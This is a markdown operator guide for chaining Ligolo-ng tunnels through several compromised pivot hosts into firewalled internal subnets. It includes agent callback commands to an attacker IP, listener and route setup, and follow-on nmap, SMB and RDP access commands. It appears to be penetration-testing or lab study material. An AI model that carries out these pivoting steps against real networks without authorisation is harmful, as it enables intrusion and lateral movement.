# Ligolo-ng - Double-Pivot / Multi-Hop Operator Notes

![Ligolo-ng Multi-Hop](../Assets/ChatGPT%20Image%20Aug%2027,%202026,%2012_38_11%20AM.png)

## Scenario

You have obtained an initial foothold on a semi-exposed DMZ host (`PH1`).

`PH1` is multi-homed: it can communicate with an internal subnet that is not directly reachable from your Attack Box.

A second compromised host (`PH2`) exists on that internal subnet. `PH2` is also multi-homed and provides access to a deeper, firewalled subnet containing your final target.

Your Attack Box cannot directly reach either internal subnet.

### Objective

Build a chained Layer-3 tunnel path:

Attack Box → PH1 → PH2 → Target Network

The key challenge is that PH2 cannot connect directly to the Ligolo-ng proxy. Its agent must connect through a listener established on PH1.

Each independent Ligolo-ng tunnel uses its own TUN interface:

- PH1 → `ligolo` → SUBNET 1
- PH2 → `ligolo2` → SUBNET 2

The same pattern can be repeated for additional pivots.

### Starting Conditions

You already have:

- A shell on PH1
- Access to PH2 through PH1
- Knowledge of the internal networks reachable from each pivot
- Ligolo-ng proxy and the appropriate agent binaries

You do not have:

- Direct Attack Box → SUBNET 1 connectivity
- Direct Attack Box → SUBNET 2 connectivity
- Direct PH2 → Ligolo proxy connectivity

### Objective State

```text
Before:

ATTACK BOX
    X
    └── SUBNET 1 ── PH1 ── SUBNET 2 ── PH2 ── TARGET


After:

ATTACK BOX
    │
    ├── ligolo  ── SUBNET 1 ── PH1
    │
    └── ligolo2 ── SUBNET 2 ── PH2 ── TARGET
```
---

## 1. Acquire Binaries

Download:

- `proxy` for the Attack Box
- `agent` matching the compromised host's OS and architecture

Transfer the appropriate agent to each pivot.

---

# 2. Attack Box — First Tunnel

## Create TUN interface

```bash
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
```

## Start proxy

Self-signed certificate:

```bash
sudo ./proxy -selfcert
```

Trusted certificate:

```bash
./proxy -certfile <cert.pem> -keyfile <key.pem>
```

Leave the proxy running.

---

# 3. First Pivot — PH1

## Transfer agent

Linux:

```bash
scp ./agent <USER>@<PH1_IP>:/tmp/agent
```

Windows:

```bash
scp ./agent.exe <USER>@<PH1_IP>:/path/to/agent.exe
```

## Execute agent

Linux:

```bash
chmod +x /tmp/agent
/tmp/agent -connect <ATTACKER_IP>:11601 -ignore-cert
```

Windows:

```powershell
.\agent.exe -connect <ATTACKER_IP>:11601 -ignore-cert
```

---

# 4. Start First Tunnel

In the Ligolo console:

```text
session
```

Select PH1.

```text
start --tun ligolo
```

Check PH1 interfaces:

```text
ifconfig
```

Identify the internal network reachable through PH1.

Example:

```text
172.16.5.15/23
```

Determine the actual network address from the CIDR.

Add the route on the Attack Box:

```bash
sudo ip route add <NET1_CIDR> dev ligolo
```

Verify:

```bash
ip route
ping -c 2 <PH1_INTERNAL_IP>
```

---

# 5. Prepare PH1 for the Second Pivot

Select the PH1 session in the Ligolo console.

Create a listener:

```text
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```

Verify:

```text
listener_list
```

The listener exists on PH1 and forwards connections to the Ligolo proxy through the existing tunnel.

---

# 6. Second Pivot — PH2

Transfer the second agent through the first pivot.

Example:

```bash
scp ./agent <USER>@<PH2_IP>:/tmp/agent
```

Windows:

```bash
scp ./agent.exe <USER>@<PH2_IP>:/path/to/agent.exe
```

## Execute PH2 agent

The second agent connects to **PH1's internal IP**, not the Attack Box directly.

Linux:

```bash
chmod +x /tmp/agent
/tmp/agent -connect <PH1_INTERNAL_IP>:11601 -ignore-cert
```

Windows:

```powershell
.\agent.exe -connect <PH1_INTERNAL_IP>:11601 -ignore-cert
```

---

# 7. Create a Second TUN Interface

The second tunnel requires a separate TUN interface.

```bash
sudo ip tuntap add user $USER mode tun ligolo2
sudo ip link set ligolo2 up
```

---

# 8. Start the Second Tunnel

In the Ligolo console:

```text
session
```

Select PH2.

Start the tunnel using the second TUN:

```text
start --tun ligolo2
```

Check PH2 interfaces:

```text
ifconfig
```

Identify the network behind PH2.

Add the route on the Attack Box:

```bash
sudo ip route add <NET2_CIDR> dev ligolo2
```

Verify:

```bash
ip route
ping -c 2 <TARGET_IP>
```

---

# 9. Final Network Access

Once the route is installed, use normal network tools.

## Nmap

```bash
nmap -sT -Pn -p- <TARGET_IP>
```

For Ligolo-ng, avoid assuming SYN scans behave like a normal local interface. The agent does not provide raw-packet forwarding; the project recommends `--unprivileged` or `-PE` when using Nmap to avoid false positives.

## SMB

```bash
nxc smb <TARGET_IP> -u <USER> -p '<PASSWORD>'
```

## RDP

```bash
xfreerdp /v:<TARGET_IP> /u:<USER> /p:'<PASSWORD>' /cert:ignore
```

Proxychains is normally unnecessary for traffic that can traverse the Layer-3 route through Ligolo-ng.

---

# 10. Third Pivot

For:

```text
Attack Box → PH1 → PH2 → PH3 → Target
```

repeat the same pattern.

Create another TUN:

```bash
sudo ip tuntap add user $USER mode tun ligolo3
sudo ip link set ligolo3 up
```

On PH2, create a listener for the next agent:

```text
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```

Connect PH3 to PH2's internal IP:

```bash
./agent -connect <PH2_INTERNAL_IP>:11601 -ignore-cert
```

Select PH3:

```text
session
```

Start it on the third TUN:

```text
start --tun ligolo3
```

Route the third network:

```bash
sudo ip route add <NET3_CIDR> dev ligolo3
```

Verify:

```bash
ping -c 2 <TARGET_IP>
```
---
## Visual Topology Reference

The diagram below shows the relationship between the Attack Box, pivot hosts, listeners, TUN interfaces, routed subnets, and the target network.

![Ligolo-ng Multi-Hop Pivot Map](../Assets/ChatGPT%20Image%20Aug%2027,%202026,%2012_43_58%20AM.png)

---

# 11. Multi-Hop Mental Model

```text
ATTACK BOX
    |
    | ligolo
    v
   PH1
    |
    | listener :11601
    v
   PH2
    |
    | listener :11601
    v
   PH3
    |
    v
 TARGET
```

Each simultaneous tunnel gets its own TUN:

```text
PH1 → ligolo
PH2 → ligolo2
PH3 → ligolo3
```

Each newly discovered network gets a route through the corresponding TUN:

```text
NET1 → ligolo
NET2 → ligolo2
NET3 → ligolo3
```

---

# 12. Complete Workflow for Multi-Hop

```text
[ ] Create TUN
[ ] Start proxy
[ ] Connect PH1 agent
[ ] Select PH1
[ ] start --tun ligolo
[ ] Identify NET1
[ ] Route NET1 → ligolo
[ ] Verify NET1
[ ] Create PH1 listener
[ ] Verify listener_list

[ ] Connect PH2 → PH1:11601
[ ] Create ligolo2
[ ] Select PH2
[ ] start --tun ligolo2
[ ] Identify NET2
[ ] Route NET2 → ligolo2
[ ] Verify NET2

[ ] Repeat for PH3+
[ ] Enumerate final target
```

# Critical Rules

**Rule 1:** The first pivot connects to the Attack Box.

**Rule 2:** The next pivot connects to the previous pivot's reachable internal IP.

**Rule 3:** Every simultaneous Ligolo tunnel needs its own TUN interface.

**Rule 4:** Every newly reachable network needs an appropriate route.

**Rule 5:** Verify the listener before troubleshooting the next agent.

**Rule 6:** Calculate the actual network address from the CIDR. Do not simply change the last octet to `.0`.

**Rule 7:** `-ignore-cert` is appropriate for self-signed lab certificates; use proper certificate validation where applicable.

---

# Quick Reference

```text
First pivot:
start --tun ligolo

Second pivot:
start --tun ligolo2

Third pivot:
start --tun ligolo3

Listener:
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp

Check listeners:
listener_list

Check agent interfaces:
ifconfig

Check sessions/tunnels:
tunnel_list

Route:
sudo ip route add <NETWORK/CIDR> dev <TUN>
```

> **Core pattern:**  
> **Agent → Session → TUN → Route → Listener → Next Agent → Next TUN → Next Route**
    
